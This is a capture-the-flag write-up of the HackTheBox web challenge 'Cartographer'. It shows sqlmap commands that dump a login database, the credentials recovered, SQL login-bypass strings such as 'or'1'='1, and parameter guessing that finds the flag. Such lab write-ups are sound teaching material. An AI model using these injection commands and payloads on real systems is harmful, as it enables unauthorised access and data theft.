---
title: Cartographer Writeup HackTheBox Web Challenge
description: HTB web challenge
date: 2019-12-01
lastmod: 2019-12-01
slug: cartographer-writeup-hackthebox-web-challenge
image: "/covers/htb.png"
tags:
  - hackthebox
  - writeup
  - web
  - http
  - burp
categories:
  - HTB
---


The challenge description is:

_Some underground hackers are developing a new command and control server. Can you break in and see what they are up to?_


![Login](/images/2019/cartographer_login.png)


The description gives no hint about where to start, so the first option is a brute-force attack on the login. Unfortunately, none of the wordlists I tried got anywhere.


The second step is SQL injection, which may well work. I start with _sqlmap_, which automates the process.


First we need to log in once and see which URL the POST parameters are sent to. They go to the site root, and the parameters are _username_ and _password_. With that we can run the tool.


The first query lists every available database:


```bash
sqlmap -u http://docker.hackthebox.eu:32093/index.php --data="username=a&password=b" -p "username" --method POST --level=5 --risk=3 --batch --dbs 
```


These are the databases. Clearly the interesting one is _cartographer_, so the next step is to list its tables.

```
available databases [5]:
[*] cartographer
[*] information_schema
[*] mysql
[*] performance_schema
[*] sys

```


To list the tables of the _cartographer_ database we run:


```bash
sqlmap -u http://docker.hackthebox.eu:32093/index.php --data="username=a&password=b" -p "username" --method POST --level=5 --risk=3 --batch -D cartographer --tables 
```

The only table is users, so now we need the users it contains.


```
users
Database: cartographer
[1 table]
+-------+
| users |
+-------+
```


To get the users, we dump the database:


```bash
sqlmap -u http://docker.hackthebox.eu:32093/index.php --data="username=a&password=b" -p "username" --method POST --level=5 --risk=3 --batch -D cartographer --dump 
```

This gives us the credentials of the only user. As you can see, the password was not meant to be brute-forced.


```
Database: cartographer
Table: users
[1 entry]
+------------------------------+----------+
| password                     | username |
+------------------------------+----------+
| mypasswordisfuckinawesome123 | admin    |
+------------------------------+----------+
```


All of the above can be obtained with a single command:

```bash
sqlmap -u http://docker.hackthebox.eu:32093/index.php --data="username=a&password=b" -p "username" --method POST --level=5 --risk=3 --batch --dbs --dump
```


We also learn which database engine is behind it, which could be used to look for vulnerabilities:

```
[21:53:25] [INFO] the back-end DBMS is MySQL
back-end DBMS: MySQL >= 5.0.12
```


A quicker way to log in is to inject SQL straight into the form. For example, any of these three strings works as both username and password:


```sql
'||'1'='1
'or'1'='1
aaa' OR '1'='1
```


After a valid login we are redirected to _http://docker.hackthebox.eu:32093/panel.php?info=home_. Looking at it, it uses _panel.php_ and takes the parameter _info=home_.


Tools such as _dirb_, which look for files and directories on the site, find nothing.


Playing with the _info=_ parameter we get a _Not Found!_, so we may be getting close.


![error](/images/2019/cartographer_error.png)


Since this is a CTF and we are looking for a flag, we try _info=flag_, and there it is.


![flag](/images/2019/cartographer_flag.png)
